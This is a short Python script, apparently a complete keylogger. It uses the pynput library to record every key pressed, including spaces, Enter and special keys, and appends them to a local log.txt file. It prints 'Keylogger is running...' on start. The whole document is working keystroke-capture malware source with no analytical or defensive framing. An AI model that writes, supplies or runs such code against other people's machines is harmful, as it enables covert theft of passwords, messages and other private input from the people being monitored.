from pynput.keyboard import Listener, Key

def log_keystroke(key):
    try:
        key = key.char
    except AttributeError:
        if key == Key.space:
            key = " "
        elif key == Key.enter:
            key = "\n"
        else:
            key = f"[{key}]"

    with open("log.txt", "a") as log_file:
        log_file.write(key)

def start_logging():
    with Listener(on_press=log_keystroke) as listener:
        listener.join()

if __name__ == "__main__":
    print("Keylogger is running...")
    start_logging()